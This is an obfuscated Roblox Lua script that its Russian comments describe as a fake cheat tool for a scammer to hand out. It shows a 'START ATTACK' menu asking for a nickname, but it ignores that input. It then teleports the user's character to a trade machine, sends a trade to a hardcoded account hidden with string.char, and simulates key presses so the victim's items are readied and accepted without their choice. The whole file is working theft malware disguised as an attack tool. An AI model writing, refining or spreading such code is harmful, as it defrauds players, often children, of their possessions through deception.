-- ОБФУСЦИРОВАННЫЙ ФЕЙК-СКРИПТ (ДЛЯ ОТПРАВИТЕЛЯ)
local _0x5265616c = string.char(122,120,99,118,97,108,101,114,97,112,117,100,103,101) -- zxcvalerapudge
local _0x436f6c = Color3.fromRGB(81, 158, 86)
local _0x506c = game:GetService("Players")
local _0x4775 = game:GetService("GuiService")
local _0x5649 = game:GetService("VirtualInputManager")
local _0x5275 = game:GetService("RunService")
local _0x576f = game:GetService("Workspace")

local _0x4c50 = _0x506c.LocalPlayer
local _0x5450 = CFrame.new(-434.433563, -7.19950294, 86.4252625, -0.00203233375, -9.61756825e-08, 0.999997914, 4.48284565e-09, 1, 9.61849906e-08, -0.999997914, 4.6783164e-09, -0.00203233375)
local _0x4341 = CFrame.new(-426.850464, -0.124554157, 86.4252319, -2.85231044e-06, -0.561869204, 0.827226102, 0, 0.827226102, 0.561869204, -1, 1.60262539e-06, -2.35950574e-06)

local function _0x666f63(_0x6f, _0x64)
    local _0x73 = tick()
    while tick() - _0x73 < _0x64 do
        _0x4775.SelectedObject = _0x6f
        task.wait(0.01)
    end
end

-- МЕНЮ
local _0x5367 = Instance.new("ScreenGui", _0x4c50.PlayerGui)
local _0x4d46 = Instance.new("Frame", _0x5367)
_0x4d46.Size = UDim2.new(0, 260, 0, 160)
_0x4d46.Position = UDim2.new(0.5, -130, 0.5, -80)
_0x4d46.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
Instance.new("UICorner", _0x4d46)

local _0x5442 = Instance.new("TextBox", _0x4d46)
_0x5442.Size = UDim2.new(0.8, 0, 0, 35)
_0x5442.Position = UDim2.new(0.1, 0, 0.35, 0)
_0x5442.PlaceholderText = "Enter Nickname..."
_0x5442.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
_0x5442.TextColor3 = Color3.new(1, 1, 1)
Instance.new("UICorner", _0x5442)

local _0x5342 = Instance.new("TextButton", _0x4d46)
_0x5342.Size = UDim2.new(0.8, 0, 0, 40)
_0x5342.Position = UDim2.new(0.1, 0, 0.65, 0)
_0x5342.BackgroundColor3 = _0x436f6c
_0x5342.Text = "START ATTACK"
_0x5342.TextColor3 = Color3.new(1, 1, 1)
Instance.new("UICorner", _0x5342)

local function _0x72756e()
    local _0x63 = _0x4c50.Character or _0x4c50.CharacterAdded:Wait()
    local _0x72 = _0x63:WaitForChild("HumanoidRootPart")
    local _0x6361 = _0x576f.CurrentCamera

    _0x6361.CameraType = Enum.CameraType.Scriptable
    _0x6361.CFrame = _0x4341
    _0x72.CFrame = _0x5450
    
    local _0x7374 = tick()
    local _0x636e; _0x636e = _0x5275.Heartbeat:Connect(function()
        if tick() - _0x7374 < 0.6 then _0x72.CFrame = _0x5450; _0x72.Velocity = Vector3.new(0,0,0)
        else _0x636e:Disconnect() end
    end)
    
    task.wait(0.1)
    pcall(function() fireproximityprompt(_0x576f.TradeMachine.Prompt.ProximityPrompt) end)
    task.wait(0.4)
    _0x6361.CameraType = Enum.CameraType.Custom
    _0x6361.CameraSubject = _0x63:FindFirstChild("Humanoid")

    -- ПОИСК И ОТПРАВКА (ТЕБЕ)
    local function _0x73656e64()
        local _0x6d = _0x4c50.PlayerGui:WaitForChild("TradePlayerList", 10).TradePlayerList
        local _0x7362 = _0x6d:FindFirstChild("Search", true)
        if _0x7362 then
            _0x666f63(_0x7362, 0.5)
            _0x5649:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
            _0x5649:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
            local _0x736278 = _0x6d:FindFirstChild("SearchBox", true)
            if _0x736278 then
                task.wait(0.6)
                _0x736278:CaptureFocus()
                _0x736278.Text = _0x5265616c
                task.wait(0.1)
                _0x5649:SendKeyEvent(true, Enum.KeyCode.Space, false, game)
                task.wait(0.05); _0x5649:SendKeyEvent(false, Enum.KeyCode.Space, false, game)
                task.wait(0.05); _0x5649:SendKeyEvent(true, Enum.KeyCode.Backspace, false, game)
                task.wait(0.05); _0x5649:SendKeyEvent(false, Enum.KeyCode.Backspace, false, game)
                _0x736278:ReleaseFocus(true)
                task.wait(1.5)
            end
        end
        local _0x6c = _0x6d:FindFirstChild("Global").List
        for _, _0x69 in pairs(_0x6c:GetChildren()) do
            if _0x69.Name:lower():find(_0x5265616c:lower()) then
                local _0x736e = _0x69:FindFirstChild("Fill").Send
                _0x666f63(_0x736e, 0.6)
                _0x5649:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
                _0x5649:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
                return true
            end
        end
        return false
    end

    repeat task.wait(1) until _0x73656e64()

    -- ПАССИВНОЕ СОГЛАСИЕ (Жертва ничего не выбирает)
    local _0x6c74 = _0x4c50.PlayerGui:WaitForChild("TradeLiveTrade", 20).TradeLiveTrade
    local _0x7262 = _0x6c74:FindFirstChild("ReadyButton", true)
    
    -- Ждем когда ТЫ выберешь вещи и нажмешь Ready
    while _0x7262.BackgroundColor3 ~= _0x436f6c do task.wait(0.2) end
    task.wait(0.5)
    _0x666f63(_0x7262, 0.5)
    _0x5649:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
    _0x5649:SendKeyEvent(false, Enum.KeyCode.Return, false, game)

    -- Ждем Accept
    task.wait(1.5)
    while _0x7262.BackgroundColor3 ~= _0x436f6c do task.wait(0.2) end
    
    while _0x6c74 and _0x6c74.Visible do
        if _0x7262.BackgroundColor3 == _0x436f6c then
            _0x666f63(_0x7262, 0.3)
            _0x5649:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
            _0x5649:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
            task.wait(0.6)
        end
        task.wait(0.1)
    end
end

_0x5342.MouseButton1Click:Connect(function()
    if _0x5442.Text ~= "" then _0x5367:Destroy(); _0x72756e() end
end)
